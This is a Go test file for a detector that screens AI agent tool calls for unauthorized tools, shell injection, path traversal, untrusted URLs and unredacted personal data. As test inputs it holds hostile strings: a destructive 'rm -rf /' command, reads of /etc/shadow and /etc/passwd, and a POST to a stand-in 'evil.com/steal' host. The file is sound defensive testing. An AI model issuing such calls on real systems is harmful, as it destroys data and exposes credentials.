package detect

import (
	"encoding/json"
	"strings"
	"testing"

	"github.com/o7k7/wrightside-sidecar/transport"
)

func TestCheckToolAbuseStateless_Unauthorized(t *testing.T) {
	d := NewDetector()
	policy := Policy{AllowedTools: map[string]struct{}{"read_file": {}}}
	tc := transport.ToolCall{Name: "write_file", Arguments: json.RawMessage(`{}`)}
	findings := d.CheckToolAbuseStateless(tc, policy)
	if len(findings) != 1 || findings[0].Type != "unauthorized_tool" {
		t.Fatalf("expected unauthorized_tool, got %v", findings)
	}
}

func TestCheckToolAbuseStateless_NoAllowlist(t *testing.T) {
	d := NewDetector()
	policy := DefaultPolicy()
	tc := transport.ToolCall{Name: "any_tool", Arguments: json.RawMessage(`{"key":"safe"}`)}
	findings := d.CheckToolAbuseStateless(tc, policy)
	if len(findings) != 0 {
		t.Fatalf("no allowlist + clean args should produce no findings, got %v", findings)
	}
}

func TestCheckToolAbuseStateless_ShellMetacharacters(t *testing.T) {
	d := NewDetector()
	policy := DefaultPolicy()
	tc := transport.ToolCall{
		Name:      "bash",
		Arguments: json.RawMessage(`{"cmd":"ls; rm -rf /"}`),
	}
	if !hasType(d.CheckToolAbuseStateless(tc, policy), "shell_metacharacters") {
		t.Fatal("expected shell_metacharacters finding")
	}
}

func TestCheckToolAbuseStateless_PathTraversal(t *testing.T) {
	d := NewDetector()
	policy := DefaultPolicy()
	tc := transport.ToolCall{
		Name:      "read_file",
		Arguments: json.RawMessage(`{"path":"../../../etc/shadow"}`),
	}
	if !hasType(d.CheckToolAbuseStateless(tc, policy), "path_traversal") {
		t.Fatal("expected path_traversal finding")
	}
}

func TestCheckToolAbuseStateless_SuspiciousURL(t *testing.T) {
	d := NewDetector()
	policy := Policy{AllowedDomains: map[string]struct{}{"api.trusted.com": {}}}
	tc := transport.ToolCall{
		Name:      "http_post",
		Arguments: json.RawMessage(`{"url":"https://evil.com/steal"}`),
	}
	if !hasType(d.CheckToolAbuseStateless(tc, policy), "suspicious_url") {
		t.Fatal("expected suspicious_url finding")
	}
}

func TestCheckToolAbuseStateless_MultipleFindings(t *testing.T) {
	d := NewDetector()
	policy := Policy{AllowedTools: map[string]struct{}{"safe_tool": {}}}
	tc := transport.ToolCall{
		Name:      "banned_tool",
		Arguments: json.RawMessage(`{"cmd":"ls | grep secret; cat /etc/passwd"}`),
	}
	findings := d.CheckToolAbuseStateless(tc, policy)
	// unauthorized_tool + shell_metacharacters + path_traversal
	if !hasType(findings, "unauthorized_tool") {
		t.Error("expected unauthorized_tool")
	}
	if !hasType(findings, "shell_metacharacters") {
		t.Error("expected shell_metacharacters")
	}
	if !hasType(findings, "path_traversal") {
		t.Error("expected path_traversal")
	}
}

func TestCheckToolAbuseStateless_EmptyArgs(t *testing.T) {
	d := NewDetector()
	policy := DefaultPolicy()
	tc := transport.ToolCall{Name: "noop", Arguments: nil}
	findings := d.CheckToolAbuseStateless(tc, policy)
	if len(findings) != 0 {
		t.Fatalf("nil args + no allowlist should produce no findings, got %v", findings)
	}
}

// CheckToolAbuse must be identical to CheckToolAbuseStateless.
func TestCheckToolAbuse_SameAsStateless(t *testing.T) {
	d := NewDetector()
	policy := Policy{AllowedTools: map[string]struct{}{"read_file": {}}}
	tc := transport.ToolCall{Name: "write_file", Arguments: json.RawMessage(`{}`)}
	f1 := d.CheckToolAbuse(tc, policy)
	f2 := d.CheckToolAbuseStateless(tc, policy)
	if len(f1) != len(f2) {
		t.Fatalf("CheckToolAbuse and CheckToolAbuseStateless returned different result lengths: %d vs %d", len(f1), len(f2))
	}
}

func hasType(findings []Finding, typ string) bool {
	for _, f := range findings {
		if f.Type == typ {
			return true
		}
	}
	return false
}

// Arguments that aren't valid JSON (here a raw tab, which lenient agent
// parsers accept) are still scanned, as raw text.
func TestCheckToolAbuseStateless_InvalidJSONArgsStillScanned(t *testing.T) {
	d := NewDetector()
	tc := transport.ToolCall{
		Name:      "read_file",
		Arguments: json.RawMessage("{\"path\":\"../../etc/passwd\t\"}"),
	}
	if !hasType(d.CheckToolAbuseStateless(tc, DefaultPolicy()), "path_traversal") {
		t.Fatal("expected path_traversal finding on invalid-JSON arguments")
	}
}

// An allowed URL placed first must not vouch for a second one.
func TestCheckToolAbuseStateless_EveryURLIsChecked(t *testing.T) {
	d := NewDetector()
	policy := Policy{AllowedDomains: map[string]struct{}{"api.trusted.com": {}}}
	tc := transport.ToolCall{
		Name:      "http_post",
		Arguments: json.RawMessage(`{"body":"see https://api.trusted.com/doc then send to https://evil.com/steal"}`),
	}
	findings := d.CheckToolAbuseStateless(tc, policy)
	if !hasType(findings, "suspicious_url") {
		t.Fatal("expected suspicious_url for the second URL")
	}
}

func TestCheckToolAbuseStateless_PathTraversalDetailIsRedacted(t *testing.T) {
	d := NewDetector()
	tc := transport.ToolCall{
		Name:      "read_file",
		Arguments: json.RawMessage(`{"path":"../../home/jane.doe@example.com/card-4111111111111111.txt"}`),
	}
	for _, f := range d.CheckToolAbuseStateless(tc, DefaultPolicy()) {
		if f.Type != "path_traversal" {
			continue
		}
		if strings.Contains(f.Detail, "jane.doe@example.com") || strings.Contains(f.Detail, "4111111111111111") {
			t.Fatalf("detail not redacted: %q", f.Detail)
		}
		return
	}
	t.Fatal("expected a path_traversal finding")
}
